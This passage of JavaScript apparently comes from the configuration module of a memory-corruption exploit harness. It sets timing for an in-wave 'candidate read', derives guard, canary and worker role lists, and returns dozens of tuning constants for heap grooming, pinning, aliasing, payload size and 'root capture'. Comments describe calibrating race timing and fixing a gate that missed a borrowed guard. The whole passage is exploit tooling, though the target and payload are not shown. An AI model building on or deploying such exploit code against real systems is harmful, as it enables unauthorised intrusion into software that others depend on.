    var CANDIDATE_READ_IN_WAVE = shot ? false : true;
    var CANDIDATE_READ_ROLE = 7;
    /*
     * Sleep between the guard signal and the candidate read. The read has to land after
     * both guards have taken their class 0x330 chunks, so it waits on the same gates as the
     * trigger and only this delay separates the two sends. Zero sends as early as the gate
     * allows, which is the starting point for a calibration run, not a tuned value.
     */
    var CANDIDATE_READ_DELAY_NS = 0;
    /* Bytes the in-wave read asks for: the same 16 bytes S13 compares to the control read. */
    var CANDIDATE_READ_BYTES = 16;

    /*
     * The path roles are the labels of the slots that carry a piece or a spare, not the fixed
     * four: a plan that borrows a path slot for the dose must not leave that label in the
     * through list, because the borrowed slot is a guard and its span is read as a guard's.
     */
    var throughRoles = ["commit"].concat(FRAGMENT_ROLES
        .concat(Array.isArray(SPARE_PATH_ROLES) ? SPARE_PATH_ROLES : [])
        .map(function(role) {
            return roleLabels[role];
        }));
    /*
     * Held roles are the ones the wave needs alive at the copy: the canary and every guard.
     * The list used to be fixed at canary plus the four production labels, so a guard borrowed
     * from a path slot was never checked: bench B fired a ten-chunk aim with a guard that the
     * gate could not notice was missing. Deriving the labels from GUARD_ROLES leaves the
     * production list byte-identical and closes the hole for every plan.
     */
    var heldRoles = ["canary"].concat(GUARD_ROLES.map(function(role) {
        return roleLabels[role];
    })).filter(function(name) {
        return workerRoles.indexOf(roleLabels.indexOf(name)) >= 0;
    });
    var overlapRoles = throughRoles.concat(heldRoles);
    var OVERLAP_COUNT = overlapRoles.length;

    /*
     * Every active role except bottleneck (1), release (9) and trigger (12).
     * Those three have separate lifecycle checks; the remaining workers must
     * signal completion before the wave can pass.
     */
    var protectedRoles = workerRoles.filter(function(role) {
        return role !== 1 && role !== 9 && role !== 12;
    });
    return {
        SLOT_SIZE,
        WAVE_READ_SIZE,
        DIRTY_FILE_SIZE,
        READBACK_FAILURE_ABORT_ATTEMPTS,
        CONDITION_TARGET_SCHEDULE,
        CACHE_BLOCK_BYTES,
        CONDITION_PIPELINE_BLOCKS,
        CONDITION_MAX_BLOCKS_PER_STORAGE,
        CONDITION_READ_OVERHEAD_BLOCKS,
        BENCH_STOP_AFTER,
        DRAIN_MODE,
        DRAIN_MAX_OPENS,
        DRAIN_OPENS_SCHEDULE,
        DRAIN_HOLD_ALL,
        RUN_INTENT,
        MAX_ADDRESS_WAVES_PER_STEP,
        MAX_COPY_WAVES_PER_STEP,
        MAX_PIN_WAVES,
        PIN_FROZEN_WAVE_REPEATS,
        DIRECT_PIN_IN_WAVE,
        DIRECT_PIN_GROUP_RELEASE,
        PIN_PHASE_SCHEDULE,
        PIN_PHASE,
        PIN_SKIP_DIRTY_WRITE,
        PIN_SKIP_BOTTLENECK,
        DIRECT_WARMUP_SCHEDULE,
        PRE_PIN_GROUPS,
        MAX_ADDRESS_CANDIDATES,
        MAX_POOL_REFINEMENT_READS,
        MAX_POOL_ANCHOR_CANDIDATES,
        MAX_METADATA_ANCHOR_CHECKS,
        MAX_METADATA_PAGE_PROBES,
        MAX_ROOT_LAYOUT_SCANS,
        CANARY_LENGTH,
        PINNING_ALLOCATION_BYTES,
        PINNING_COST_LOCKED,
        PINNING_COST_CANDIDATE,
        MAX_PLAUSIBLE_PIN_BYTES,
        HEAP_JITTER_BYTES,
        ALIAS_OFFSET,
        ALIAS_OFFSET_BUCKETS,
        ALIAS_READBACK_SLOTS,
        DRAIN_PROBE_BLOCKS,
        MARKER_OFFSET,
        MARKER_OFFSET_SCHEDULE,
        PAYLOAD_BYTES,
        SHOT_PLAN_MODE,
        LADDER_GUARD_COUNT,
        LADDER_MAX_RUN_PAGES,
        LADDER_ATTEMPT_LIMIT,
        LADDER_CONFIRM_SHORTS,
        LADDER_HOLD_AFTER_HIT,
        SHOT_PLAN_MAX_GUARDS,
        SHOT_PLAN_HOLD_RUNG,
        SHOT_PLAN_GUARD_DELAYS,
        FRAGMENT_ROLES,
        SPARE_PATH_ROLES,
        PATH_SPARE_SCHEDULE,
        PATH_SPARE_PHASE,
        BENCH_ATTEMPT_LIMIT,
        STOP_ON_DISPLACED_READBACK,
        CONTROL_ATTEMPT,
        WINDOW_MINIMUM_CACHE_HELD,
        FIELD_MINIMUM_CACHE_HELD,
        EXPECTED_COPY_TRIGGER,
        CACHE_FLOOR_SCHEDULE,
        CACHE_FLOOR_CLAMP_LAST,
        WAVE_PHASE_MARKERS,
        TRACE_GROUP_CYCLE,
        MONITORING_ROUNDS,
        CACHE_READ_SIZE,
        WINDOW_SCORE_BYTES,
        WINDOW_SCORE_STRIDE,
        GROOM_FILL_BLOCKS,
        GROOM_BLOCK_SIZE,
        CONTROL_SIZE,
        ROOT_CAPTURE_SIZE,
        ROOT_CAPTURE_BACK,
        ROOT_CAPTURE_GAP,
        ROOT_CAPTURE_CHUNK,
        ROOT_CAPTURE_CHUNKS,
        CACHE_ALIAS_PREFIX,
        roleDelays,
        GUARD_ROLES,
        guardDelays,
        TRIGGER_DELAY_SCHEDULE,
        baselineRoleDelays,
        baselineGuardDelays,
        roleLabels,
        roleShort,
        workerRoles,
        WORKER_COUNT,
        PIN_WORKER_ROLES,
        CANDIDATE_READ_IN_WAVE,
        CANDIDATE_READ_ROLE,
        CANDIDATE_READ_DELAY_NS,
        CANDIDATE_READ_BYTES,
        throughRoles,
        heldRoles,
        overlapRoles,
        OVERLAP_COUNT,
        protectedRoles
    };
}
